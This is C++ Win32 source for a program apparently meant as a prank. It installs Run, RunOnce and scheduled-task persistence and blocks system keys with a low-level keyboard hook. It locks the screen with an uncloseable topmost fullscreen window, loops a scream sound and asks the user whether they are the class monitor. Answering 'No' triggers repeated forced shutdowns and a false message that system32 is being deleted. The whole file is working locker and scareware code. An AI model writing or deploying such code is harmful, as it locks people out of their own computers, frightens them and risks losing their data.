#include "Quest.h"
#include "resource.h"

#pragma comment(lib, "winmm.lib")

#define ID_BTN_YES 101
#define ID_BTN_NO  102
#define TIMER_SHUTDOWN 1

// ============================================================
//  Глобальные
// ============================================================
const char* MUTEX_MAIN = "Global\\StarostaPrank_Main";

static int    g_mode = 0;
static HWND   g_hBtnYes = NULL;
static HWND   g_hBtnNo = NULL;
static bool   g_shouldDeleteSelf = false;

static HFONT  g_hFontBtn = NULL;
static HFONT  g_hFontTitle = NULL;
static HFONT  g_hFontPrank = NULL;
static HHOOK  g_hKbHook = NULL;
static HANDLE g_hMainMutex = NULL;
static HWND   g_hMainWnd = NULL;

// ============================================================
//  Модуль: маркер
// ============================================================
void GetStopMarkerPath(char* outPath, size_t size) {
    char tmp[MAX_PATH] = {};
    GetTempPathA(MAX_PATH, tmp);
    snprintf(outPath, size, "%sStarostaPrank_Stop.marker", tmp);
}
void CreateStopMarker() {
    char markerPath[MAX_PATH] = {};
    GetStopMarkerPath(markerPath, sizeof(markerPath));
    HANDLE h = CreateFileA(markerPath, GENERIC_WRITE, 0, NULL,
        CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h != INVALID_HANDLE_VALUE) CloseHandle(h);
}
void DeleteStopMarker() {
    char markerPath[MAX_PATH] = {};
    GetStopMarkerPath(markerPath, sizeof(markerPath));
    DeleteFileA(markerPath);
}
bool IsStopMarkerPresent() {
    char markerPath[MAX_PATH] = {};
    GetStopMarkerPath(markerPath, sizeof(markerPath));
    return (GetFileAttributesA(markerPath) != INVALID_FILE_ATTRIBUTES);
}

// ============================================================
//  Модуль: персистентность
// ============================================================
static void SetRegistryValueInRun(const char* subKey, const char* valueName) {
    HKEY hKey = NULL;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, subKey, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        char exePath[MAX_PATH] = {};
        GetModuleFileNameA(NULL, exePath, MAX_PATH);
        char quotedPath[MAX_PATH + 4] = {};
        snprintf(quotedPath, sizeof(quotedPath), "\"%s\"", exePath);
        RegSetValueExA(hKey, valueName, 0, REG_SZ,
            (const BYTE*)quotedPath, (DWORD)strlen(quotedPath) + 1);
        RegCloseKey(hKey);
    }
}
static void DeleteRegistryValueInRun(const char* subKey, const char* valueName) {
    HKEY hKey = NULL;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, subKey, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegDeleteValueA(hKey, valueName);
        RegCloseKey(hKey);
    }
}

void SetAutoStart(bool enable) {
    const char* subKey = "Software\\Microsoft\\Windows\\CurrentVersion\\Run";
    const char* name = "StarostaPrank";
    if (enable) SetRegistryValueInRun(subKey, name);
    else        DeleteRegistryValueInRun(subKey, name);
}

void SetRunOnce(bool enable) {
    const char* subKey = "Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce";
    const char* name = "StarostaPrank";
    if (enable) SetRegistryValueInRun(subKey, name);
    else        DeleteRegistryValueInRun(subKey, name);
}

void SetScheduledTask(bool enable) {
    char exePath[MAX_PATH] = {};
    GetModuleFileNameA(NULL, exePath, MAX_PATH);

    char cmd[MAX_PATH * 3] = {};
    if (enable) {
        snprintf(cmd, sizeof(cmd),
            "schtasks /Create /TN \"StarostaPrankTask\" "
            "/TR \"\\\"%s\\\"\" /SC ONLOGON /RL HIGHEST /F", exePath);
    }
    else {
        snprintf(cmd, sizeof(cmd),
            "schtasks /Delete /TN \"StarostaPrankTask\" /F");
    }

    STARTUPINFOA si = {};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    PROCESS_INFORMATION pi = {};
    if (CreateProcessA(NULL, cmd, NULL, NULL, FALSE,
        CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 10000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
}

void InstallAllPersistence() {
    SetAutoStart(true);
    SetRunOnce(true);
    SetScheduledTask(true);
}

void RemoveAllPersistence() {
    SetAutoStart(false);
    SetRunOnce(false);
    SetScheduledTask(false);
    RegDeleteKeyA(HKEY_CURRENT_USER, "Software\\StarostaPrank");
}

// ============================================================
//  Модуль: самоудаление / shutdown
// ============================================================
void ExecuteSelfDelete() {
    char exePath[MAX_PATH] = {};
    GetModuleFileNameA(NULL, exePath, MAX_PATH);

    char cmd[MAX_PATH * 2] = {};
    snprintf(cmd, sizeof(cmd),
        "cmd.exe /c ping 127.0.0.1 -n 3 > nul & del /f /q \"%s\"", exePath);

    STARTUPINFOA si = {};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    PROCESS_INFORMATION pi = {};
    if (CreateProcessA(NULL, cmd, NULL, NULL, FALSE,
        CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
}

void ScheduleShutdown() { system("shutdown /s /f /t 5"); }
void AbortShutdown() { system("shutdown /a"); }

void CleanupAndScheduleSelfDelete() {
    StopSound();                  // ← звук обрывается сразу
    RemoveAllPersistence();
    g_shouldDeleteSelf = true;
    CreateStopMarker();
}

// ============================================================
//  Модуль: хук клавиатуры
// ============================================================
static LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION) {
        KBDLLHOOKSTRUCT* kb = (KBDLLHOOKSTRUCT*)lParam;
        bool isDown = (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN);
        if (!isDown) return CallNextHookEx(g_hKbHook, nCode, wParam, lParam);

        if (kb->vkCode == VK_LWIN || kb->vkCode == VK_RWIN) return 1;

        if (GetAsyncKeyState(VK_MENU) & 0x8000) {
            if (kb->vkCode == VK_TAB || kb->vkCode == VK_ESCAPE || kb->vkCode == VK_F4)
                return 1;
        }
        if ((GetAsyncKeyState(VK_CONTROL) & 0x8000) && kb->vkCode == VK_ESCAPE)
            return 1;
        if ((GetAsyncKeyState(VK_LWIN) & 0x8000) || (GetAsyncKeyState(VK_RWIN) & 0x8000)) {
            switch (kb->vkCode) {
            case 'D': case 'M': case 'R': case 'E': case 'L':
                return 1;
            }
        }
    }
    return CallNextHookEx(g_hKbHook, nCode, wParam, lParam);
}

HHOOK InstallKeyboardHook() {
    g_hKbHook = SetWindowsHookExA(WH_KEYBOARD_LL, LowLevelKeyboardProc,
        GetModuleHandleA(NULL), 0);
    return g_hKbHook;
}
void UninstallKeyboardHook(HHOOK hook) {
    if (hook) {
        UnhookWindowsHookEx(hook);
        if (hook == g_hKbHook) g_hKbHook = NULL;
    }
}

// ============================================================
//  Модуль: звук (из ресурса, циклично, пока окно открыто)
// ============================================================
static bool g_soundPlaying = false;

void InitSound() {
    // WAV уже внутри exe — PlaySound разберётся сам
}

void StartLoopingSound() {
    if (g_soundPlaying) return;

    BOOL ok = PlaySoundA(
        MAKEINTRESOURCEA(IDR_WAVE_SCREAM),
        GetModuleHandleA(NULL),
        SND_RESOURCE | SND_ASYNC | SND_LOOP | SND_NODEFAULT);

    g_soundPlaying = (ok != FALSE);
}

void StopSound() {
    if (!g_soundPlaying) return;
    PlaySoundA(NULL, NULL, 0);
    g_soundPlaying = false;
}

void ShutdownSound() {
    StopSound();
}

// ============================================================
//  WndProc
// ============================================================
LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    switch (msg) {
    case WM_CREATE: {
        g_hMainWnd = hwnd;
        g_hFontBtn = CreateFontA(
            36, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE,
            DEFAULT_CHARSET, OUT_OUTLINE_PRECIS, CLIP_DEFAULT_PRECIS,
            CLEARTYPE_QUALITY, VARIABLE_PITCH, "Segoe UI");
        g_hBtnYes = CreateWindowExA(0, "BUTTON", "Да",
            WS_TABSTOP | WS_VISIBLE | WS_CHILD | BS_PUSHBUTTON,
            0, 0, 220, 80, hwnd, (HMENU)ID_BTN_YES,
            ((LPCREATESTRUCT)lParam)->hInstance, NULL);
        g_hBtnNo = CreateWindowExA(0, "BUTTON", "Нет",
            WS_TABSTOP | WS_VISIBLE | WS_CHILD | BS_PUSHBUTTON,
            0, 0, 220, 80, hwnd, (HMENU)ID_BTN_NO,
            ((LPCREATESTRUCT)lParam)->hInstance, NULL);
        SendMessageA(g_hBtnYes, WM_SETFONT, (WPARAM)g_hFontBtn, TRUE);
        SendMessageA(g_hBtnNo, WM_SETFONT, (WPARAM)g_hFontBtn, TRUE);
        ShutdownBlockReasonCreate(hwnd, L"Программа ещё работает");
        break;
    }
    case WM_SIZE: {
        int width = LOWORD(lParam);
        int height = HIWORD(lParam);
        int btnW = 220, btnH = 80, gap = 40;
        int cx = width / 2;
        int cy = height / 2 + 60;
        MoveWindow(g_hBtnYes, cx - btnW - gap / 2, cy, btnW, btnH, TRUE);
        MoveWindow(g_hBtnNo, cx + gap / 2, cy, btnW, btnH, TRUE);
        break;
    }
    case WM_COMMAND: {
        if (HIWORD(wParam) != BN_CLICKED) break;
        if (g_mode != 0) break;
        if (LOWORD(wParam) == ID_BTN_YES) {
            CleanupAndScheduleSelfDelete();
            MessageBoxExA(NULL, "Отлично, мы запомним", "Информация",
                MB_OK | MB_ICONINFORMATION | MB_TOPMOST | MB_SETFOREGROUND | MB_TASKMODAL, 0);
            DestroyWindow(hwnd);
        }
        else if (LOWORD(wParam) == ID_BTN_NO) {
            g_mode = 1;
            ShowWindow(g_hBtnYes, SW_HIDE);
            ShowWindow(g_hBtnNo, SW_HIDE);
            InvalidateRect(hwnd, NULL, TRUE);
            UpdateWindow(hwnd);
            ScheduleShutdown();
        }
        break;
    }
    case WM_TIMER:
        if (wParam == TIMER_SHUTDOWN && g_mode == 1) ScheduleShutdown();
        break;
    case WM_ACTIVATEAPP:
        if (!wParam) {
            SetWindowPos(hwnd, HWND_TOPMOST, 0, 0, 0, 0,
                SWP_NOMOVE | SWP_NOSIZE | SWP_SHOWWINDOW);
            SetForegroundWindow(hwnd);
            BringWindowToTop(hwnd);
        }
        break;
    case WM_WINDOWPOSCHANGING: {
        WINDOWPOS* wp = (WINDOWPOS*)lParam;
        wp->hwndInsertAfter = HWND_TOPMOST;
        wp->flags &= ~(SWP_HIDEWINDOW);
        break;
    }
    case WM_SIZING: {
        RECT* r = (RECT*)lParam;
        r->left = 0; r->top = 0;
        r->right = GetSystemMetrics(SM_CXSCREEN);
        r->bottom = GetSystemMetrics(SM_CYSCREEN);
        return TRUE;
    }
    case WM_MOVING: {
        RECT* r = (RECT*)lParam;
        r->left = 0; r->top = 0;
        r->right = GetSystemMetrics(SM_CXSCREEN);
        r->bottom = GetSystemMetrics(SM_CYSCREEN);
        return TRUE;
    }
    case WM_KILLFOCUS:
        SetWindowPos(hwnd, HWND_TOPMOST, 0, 0, 0, 0,
            SWP_NOMOVE | SWP_NOSIZE | SWP_NOACTIVATE);
        SetForegroundWindow(hwnd);
        break;
    case WM_SYSCOMMAND:
        switch (wParam & 0xFFF0) {
        case SC_CLOSE: case SC_MINIMIZE: case SC_MAXIMIZE:
        case SC_RESTORE: case SC_MOVE: case SC_SIZE:
        case SC_MONITORPOWER: case SC_SCREENSAVE:
            return 0;
        }
        break;
    case WM_PAINT: {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(hwnd, &ps);
        RECT rect; GetClientRect(hwnd, &rect);
        HBRUSH hBrush = CreateSolidBrush(g_mode == 0 ? RGB(24, 28, 36) : RGB(15, 15, 15));
        FillRect(hdc, &rect, hBrush);
        DeleteObject(hBrush);
        SetBkMode(hdc, TRANSPARENT);
        if (g_mode == 0) {
            if (!g_hFontTitle) g_hFontTitle = CreateFontA(
                64, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE,
                DEFAULT_CHARSET, OUT_OUTLINE_PRECIS, CLIP_DEFAULT_PRECIS,
                CLEARTYPE_QUALITY, VARIABLE_PITCH, "Segoe UI");
            HFONT old = (HFONT)SelectObject(hdc, g_hFontTitle);
            SetTextColor(hdc, RGB(255, 255, 255));
            RECT tr = rect; tr.bottom = rect.bottom / 2 + 10;
            DrawTextA(hdc, "Ты староста?", -1, &tr, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
            SelectObject(hdc, old);
        }
        else {
            if (!g_hFontPrank) g_hFontPrank = CreateFontA(
                52, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE,
                DEFAULT_CHARSET, OUT_OUTLINE_PRECIS, CLIP_DEFAULT_PRECIS,
                CLEARTYPE_QUALITY, VARIABLE_PITCH, "Segoe UI");
            HFONT old = (HFONT)SelectObject(hdc, g_hFontPrank);
            SetTextColor(hdc, RGB(235, 64, 52));
            DrawTextA(hdc, "Печально, папка system32 удаляется...", -1, &rect,
                DT_CENTER | DT_VCENTER | DT_SINGLELINE);
            SelectObject(hdc, old);
        }
        EndPaint(hwnd, &ps);
        break;
    }
    case WM_CLOSE:
        return 0;
    case WM_DESTROY: {
        KillTimer(hwnd, TIMER_SHUTDOWN);
        ShutdownBlockReasonDestroy(hwnd);
        if (g_hFontBtn) { DeleteObject(g_hFontBtn);   g_hFontBtn = NULL; }
        if (g_hFontTitle) { DeleteObject(g_hFontTitle); g_hFontTitle = NULL; }
        if (g_hFontPrank) { DeleteObject(g_hFontPrank); g_hFontPrank = NULL; }
        PostQuitMessage(0);
        break;
    }
    default:
        return DefWindowProcA(hwnd, msg, wParam, lParam);
    }
    return 0;
}

// ============================================================
//  Модули инициализации/остановки подсистем
// ============================================================
bool InitMutex() {
    HANDLE hExisting = OpenMutexA(SYNCHRONIZE, FALSE, MUTEX_MAIN);
    if (hExisting) { CloseHandle(hExisting); return false; }
    g_hMainMutex = CreateMutexA(NULL, FALSE, MUTEX_MAIN);
    return (g_hMainMutex != NULL);
}

void ShutdownMutex() {
    if (g_hMainMutex) { CloseHandle(g_hMainMutex); g_hMainMutex = NULL; }
}

bool InitWindowClass(HINSTANCE hInstance, const char* className) {
    WNDCLASSA wc = {};
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInstance;
    wc.lpszClassName = className;
    wc.hCursor = LoadCursor(NULL, IDC_ARROW);
    return RegisterClassA(&wc) != 0;
}

bool InitMainWindow(HINSTANCE hInstance, const char* className) {
    g_hMainWnd = CreateWindowExA(
        WS_EX_TOPMOST, className, "Проверка",
        WS_POPUP | WS_VISIBLE,
        0, 0,
        GetSystemMetrics(SM_CXSCREEN),
        GetSystemMetrics(SM_CYSCREEN),
        NULL, NULL, hInstance, NULL);
    return (g_hMainWnd != NULL);
}

void ShutdownWindow() {
    if (g_hMainWnd && IsWindow(g_hMainWnd)) {
        DestroyWindow(g_hMainWnd);
        g_hMainWnd = NULL;
    }
}

void InitWatchdog() { SpawnWatchdog(); }
void InitKeyboardHook() { InstallKeyboardHook(); }
void InitPersistence() { InstallAllPersistence(); }

void ShutdownKeyboardHook() {
    UninstallKeyboardHook(g_hKbHook);
    g_hKbHook = NULL;
}

// ============================================================
//  ★ ЕДИНАЯ ТОЧКА ВХОДА ★
// ============================================================
bool InitializeApp(HINSTANCE hInstance, const char* className) {
    DeleteStopMarker();

    if (!InitMutex()) return false;

    InitPersistence();

    if (!InitWindowClass(hInstance, className)) return false;

    if (!InitMainWindow(hInstance, className)) return false;

    InitWatchdog();

    InitKeyboardHook();

    // Звук из ресурса — стартует сразу и играет, пока окно открыто
    InitSound();
    StartLoopingSound();

    return true;
}

// ============================================================
//  ★ ЕДИНАЯ ТОЧКА ОСТАНОВКИ ★
// ============================================================
void ShutdownApp() {
    ShutdownKeyboardHook();
    ShutdownSound();

    if (g_shouldDeleteSelf) ExecuteSelfDelete();

    ShutdownMutex();
}

// ============================================================
//  RunMessageLoop
// ============================================================
void RunMessageLoop() {
    MSG msg = {};
    while (GetMessageA(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessageA(&msg);
    }
}

// ============================================================
//  WinMain
// ============================================================
int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance,
    LPSTR lpCmdLine, int nCmdShow) {
    (void)hPrevInstance;
    (void)nCmdShow;

    if (lpCmdLine && strstr(lpCmdLine, "--watchdog")) {
        return RunWatchdog();
    }

    if (!InitializeApp(hInstance, "StarostaPrankWindow")) {
        return 0;
    }

    RunMessageLoop();
    ShutdownApp();
    return 0;
}
